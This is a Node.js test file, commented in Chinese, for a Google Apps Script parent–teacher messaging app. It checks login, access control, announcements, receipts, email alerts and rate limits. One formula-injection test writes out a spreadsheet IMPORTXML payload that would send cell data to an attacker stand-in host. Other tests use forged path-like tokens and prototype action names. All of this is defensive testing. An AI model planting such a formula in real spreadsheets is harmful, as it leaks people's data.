/**
 * 後端自動測試：node --test tests/
 * 不需要 Google 帳號，在本機以模擬服務執行 Code.gs + Setup.gs。
 */
const test = require('node:test');
const assert = require('node:assert/strict');
const { createGas } = require('./gas-mock');

function setup(n = 3) {
  const env = createGas();
  const cls = env.setupClass(n);
  const g = env.g;
  // JSON 來回轉換：模擬 google.script.run 的序列化，也避開 vm 跨 realm 的物件比對問題
  const plain = (x) => JSON.parse(JSON.stringify(x));
  const login = (code) => plain(g.login(code));
  const tokenOf = (code) => { const r = login(code); assert.ok(r.ok, '登入應成功：' + JSON.stringify(r)); return r.token; };
  const api = (token, action, data) => plain(g.api({ token, action, data }));
  const ok = (res) => { assert.ok(res.ok, '應成功：' + JSON.stringify(res)); return res.data; };
  return { env, g, cls, login, tokenOf, api, ok };
}

test('初始化與通行碼：只存雜湊、不存明碼與姓名', () => {
  const { env, cls } = setup(5);
  assert.equal(Object.keys(cls.codes).length, 5);
  Object.values(cls.codes).forEach((c) => assert.match(c, /^[A-HJ-NP-Z2-9]{4}-[A-HJ-NP-Z2-9]{4}$/));
  const parents = env.rows('家長');
  assert.deepEqual(parents[0], ['座號', '通行碼雜湊', '啟用', '最後登入']);
  const flat = JSON.stringify(parents) + JSON.stringify([...env.props.values()]);
  Object.values(cls.codes).forEach((c) => {
    assert.ok(!flat.includes(c) && !flat.includes(c.replace('-', '')), '家長表與屬性不可含明碼');
  });
  assert.ok(!flat.includes(cls.teacher.replace(/-/g, '')), '不可存老師明碼');
  // 重跑不覆蓋既有座號，只補新座號
  env.answer('6');
  env.g['產生全班家長通行碼']();
  assert.equal(env.rows('通行碼發放（發完請刪除）').length - 1, 1);
  env.g['刪除通行碼發放表']();
  assert.equal(env.sheets.has('通行碼發放（發完請刪除）'), false);
});

test('登入：錯誤碼失敗；大小寫、空白、破折號不影響', () => {
  const { login, cls } = setup();
  assert.equal(login('WRONG-CODE').ok, false);
  assert.equal(login('').ok, false);
  assert.equal(login(null).ok, false);
  const c = cls.codes[2];
  const r = login('  ' + c.toLowerCase().replace('-', ' ') + ' ');
  assert.equal(r.ok, true);
  assert.equal(r.role, 'parent');
  assert.equal(login('teacher pass 2026').role, 'teacher');
});

test('無效或偽造 token 一律要求重新登入', () => {
  const { api } = setup();
  for (const t of [undefined, '', 'x', 'a'.repeat(64), '../S_' + 'a'.repeat(60)]) {
    const r = api(t, 'home');
    assert.equal(r.ok, false);
    assert.equal(r.auth, true);
  }
});

test('家長只看得到自己座號的留言，偽造座號無效', () => {
  const { tokenOf, api, ok, cls } = setup();
  const p1 = tokenOf(cls.codes[1]);
  const p2 = tokenOf(cls.codes[2]);
  const t = tokenOf(cls.teacher);
  ok(api(p1, 'send', { text: '1號的祕密' }));
  ok(api(t, 'reply', { seat: 1, text: '給1號的回覆' }));
  ok(api(p2, 'send', { text: '2號的話', seat: 1 })); // 偷塞 seat 也沒用

  const th2 = ok(api(p2, 'thread', { seat: 1 }));
  assert.equal(th2.seat, 2);
  assert.deepEqual(th2.messages.map((m) => m.text), ['2號的話']);
  const th1 = ok(api(p1, 'thread'));
  assert.deepEqual(th1.messages.map((m) => m.text), ['1號的祕密', '給1號的回覆']);

  const home2 = ok(api(p2, 'home'));
  assert.equal(JSON.stringify(home2).includes('祕密'), false);
});

test('家長不能呼叫老師功能，也不能呼叫不存在或原型上的操作', () => {
  const { tokenOf, api, cls } = setup();
  const p = tokenOf(cls.codes[1]);
  for (const action of ['createAnn', 'deleteAnn', 'receipts', 'reply', 'constructor', '__proto__', 'toString', 'hasOwnProperty']) {
    const r = api(p, action, { title: 'x', content: 'y', seat: 2, id: 'x', text: 'hi' });
    assert.equal(r.ok, false, action);
    assert.equal(r.error, '不允許的操作');
  }
});

test('公告、回條簽名、未簽名單、重複簽名、刪除', () => {
  const { env, tokenOf, api, ok, cls } = setup(4);
  const t = tokenOf(cls.teacher);
  const { id } = ok(api(t, 'createAnn', { title: '校外教學', content: '12/20 出發\n請簽回條', needReceipt: true, deadline: '2026-12-15' }));
  ok(api(t, 'createAnn', { title: '一般公告', content: '週五穿運動服', needReceipt: false }));

  const p3 = tokenOf(cls.codes[3]);
  let home = ok(api(p3, 'home'));
  assert.equal(home.seat, 3);
  assert.equal(home.announcements.length, 2);
  const a = home.announcements.find((x) => x.id === id);
  assert.equal(a.needReceipt, true);
  assert.equal(a.signed, false);
  assert.equal(a.content, '12/20 出發\n請簽回條');

  ok(api(p3, 'sign', { id, note: '會準時到' }));
  const dup = api(p3, 'sign', { id });
  assert.equal(dup.ok, false);
  home = ok(api(p3, 'home'));
  assert.equal(home.announcements.find((x) => x.id === id).signed, true);

  const noReceiptId = home.announcements.find((x) => !x.needReceipt).id;
  assert.equal(api(p3, 'sign', { id: noReceiptId }).ok, false);

  const r = ok(api(t, 'receipts', { id }));
  assert.deepEqual(r.unsigned, [1, 2, 4]);
  assert.deepEqual(r.signed.map((s) => [s.seat, s.note]), [[3, '會準時到']]);
  const th = ok(api(t, 'home'));
  assert.equal(th.announcements.find((x) => x.id === id).signedCount, 1);
  assert.equal(th.announcements.find((x) => x.id === id).total, 4);

  ok(api(t, 'deleteAnn', { id }));
  assert.equal(ok(api(p3, 'home')).announcements.length, 1);
  assert.equal(api(p3, 'sign', { id }).ok, false);
  assert.equal(env.rows('回條').length, 2); // 表頭 + 1 筆
});

test('逾期簽名會標示', () => {
  const { env, tokenOf, api, ok, cls } = setup(2);
  env.setNow('2026-12-01T09:00:00+08:00');
  const t = tokenOf(cls.teacher);
  const { id } = ok(api(t, 'createAnn', { title: 'A', content: 'B', needReceipt: true, deadline: '2026-12-03' }));
  ok(api(tokenOf(cls.codes[1]), 'sign', { id }));
  env.setNow('2026-12-04T08:00:00+08:00');
  ok(api(tokenOf(cls.codes[2]), 'sign', { id }));
  const r = ok(api(t, 'receipts', { id }));
  assert.deepEqual(r.signed.map((s) => s.late), [false, true]);
});

test('家長留言寄 Email 給老師；老師回覆不寄信；已讀狀態正確', () => {
  const { env, tokenOf, api, ok, cls } = setup();
  env.rows('設定').find((r) => r[0] === '通知Email')[1] = 'teacher@example.com';
  const p = tokenOf(cls.codes[2]);
  const t = tokenOf(cls.teacher);
  ok(api(p, 'send', { text: '孩子今天請假' }));
  assert.equal(env.mails.length, 1);
  assert.equal(env.mails[0].to, 'teacher@example.com');
  assert.match(env.mails[0].subject, /2 號家長有新留言/);
  assert.match(env.mails[0].body, /孩子今天請假/);
  assert.match(env.mails[0].body, /script\.google\.com/);

  let th = ok(api(t, 'home'));
  assert.equal(th.threads[0].seat, 2);
  assert.equal(th.threads[0].unread, 1);
  ok(api(t, 'thread', { seat: 2 }));
  th = ok(api(t, 'home'));
  assert.equal(th.threads.find((x) => x.seat === 2).unread, 0);

  ok(api(t, 'reply', { seat: 2, text: '收到，早日康復' }));
  assert.equal(env.mails.length, 1);
  assert.equal(ok(api(p, 'home')).unread, 1);
  ok(api(p, 'thread'));
  assert.equal(ok(api(p, 'home')).unread, 0);

  assert.equal(api(t, 'reply', { seat: 99, text: 'x' }).ok, false);

  env.rows('設定').find((r) => r[0] === 'Email含留言內容')[1] = '否';
  ok(api(p, 'send', { text: '不該出現在信裡' }));
  assert.ok(!env.mails[1].body.includes('不該出現在信裡'));
});

test('公式注入：= 開頭的文字以純文字保存並原樣讀回', () => {
  const { env, tokenOf, api, ok, cls } = setup();
  const p = tokenOf(cls.codes[1]);
  const evil = '=IMPORTXML("http://evil.example/?"&A1,"//a")';
  ok(api(p, 'send', { text: evil }));
  ok(api(p, 'send', { text: '+886 912' }));
  const msgs = env.rows('留言').slice(1).map((r) => r[4]);
  assert.ok(msgs.every((m) => !String(m).startsWith('#FORMULA')), JSON.stringify(msgs));
  assert.deepEqual(ok(api(p, 'thread')).messages.map((m) => m.text), [evil, '+886 912']);
});

test('輸入驗證：空白、過長、截止日格式', () => {
  const { tokenOf, api, cls } = setup();
  const p = tokenOf(cls.codes[1]);
  const t = tokenOf(cls.teacher);
  assert.equal(api(p, 'send', { text: '   ' }).ok, false);
  assert.equal(api(p, 'send', { text: 'a'.repeat(1001) }).ok, false);
  assert.equal(api(t, 'createAnn', { title: '', content: 'x' }).ok, false);
  assert.equal(api(t, 'createAnn', { title: 'x', content: 'y', needReceipt: true, deadline: '12/15' }).ok, false);
  assert.equal(api(t, 'createAnn', { title: 'x'.repeat(61), content: 'y' }).ok, false);
});

test('留言頻率限制', () => {
  const { tokenOf, api, cls } = setup();
  const p = tokenOf(cls.codes[1]);
  for (let i = 0; i < 15; i++) assert.equal(api(p, 'send', { text: 'm' + i }).ok, true);
  const r = api(p, 'send', { text: 'too many' });
  assert.equal(r.ok, false);
  assert.match(r.error, /太頻繁/);
});

test('重設通行碼後舊碼與舊登入失效；停用座號無法登入且不列入未簽', () => {
  const { env, g, tokenOf, api, ok, login, cls } = setup(3);
  const old = tokenOf(cls.codes[1]);
  env.answer('1');
  g['重設單一座號通行碼']();
  const newCode = env.alerts.at(-1).match(/[A-Z2-9]{4}-[A-Z2-9]{4}/)[0];
  assert.equal(login(cls.codes[1]).ok, false);
  assert.equal(api(old, 'home').auth, true);
  assert.equal(login(newCode).ok, true);

  const p2 = tokenOf(cls.codes[2]);
  env.answer('2');
  g['停用單一座號']();
  assert.equal(login(cls.codes[2]).ok, false);
  assert.equal(api(p2, 'home').auth, true);
  const t = tokenOf(cls.teacher);
  const { id } = ok(api(t, 'createAnn', { title: 'x', content: 'y', needReceipt: true }));
  assert.deepEqual(ok(api(t, 'receipts', { id })).unsigned, [1, 3]);

  // 更換老師通行碼，舊老師登入失效
  env.answer('ANOTHER-TEACHER-99');
  g['設定老師通行碼']();
  assert.equal(api(t, 'home').auth, true);
});

test('登出後 token 失效', () => {
  const { tokenOf, api, ok, cls } = setup();
  const p = tokenOf(cls.codes[1]);
  ok(api(p, 'logout'));
  assert.equal(api(p, 'home').auth, true);
});

test('一鍵設定：依序完成班級名稱、老師通行碼、家長通行碼', () => {
  const env = createGas();
  env.answer('三年二班', 'short', 'MY-TEACHER-CODE-1', '4');
  env.g['一鍵設定']();
  const plain = (x) => JSON.parse(JSON.stringify(x));
  assert.equal(env.g.getPublicInfo().className, '三年二班');
  assert.ok(env.alerts.some((a) => a.includes('太短')));
  assert.equal(plain(env.g.login('my teacher code 1')).role, 'teacher');
  const codes = env.rows('通行碼發放（發完請刪除）').slice(1);
  assert.equal(codes.length, 4);
  assert.equal(plain(env.g.login(codes[0][1])).role, 'parent');
  assert.match(env.alerts.at(-1), /新增部署作業/);

  // 再執行一次：不換老師碼、座號增加只補新的
  env.answer('三年二班', 'NO', '5');
  env.g['一鍵設定']();
  assert.equal(plain(env.g.login('my teacher code 1')).role, 'teacher');
  assert.equal(env.rows('通行碼發放（發完請刪除）').length - 1, 1);
});

test('單檔版：合併後可直接執行，網頁內嵌 HTML', () => {
  const { build } = require('../tools/build-single');
  const env = createGas({ source: build() });
  const { codes } = env.setupClass(2);
  const out = env.g.doGet();
  assert.match(out.html, /<!DOCTYPE html>/);
  assert.ok(out.html.includes('google.script.run'));
  assert.equal(JSON.parse(JSON.stringify(env.g.login(codes[1]))).role, 'parent');
});
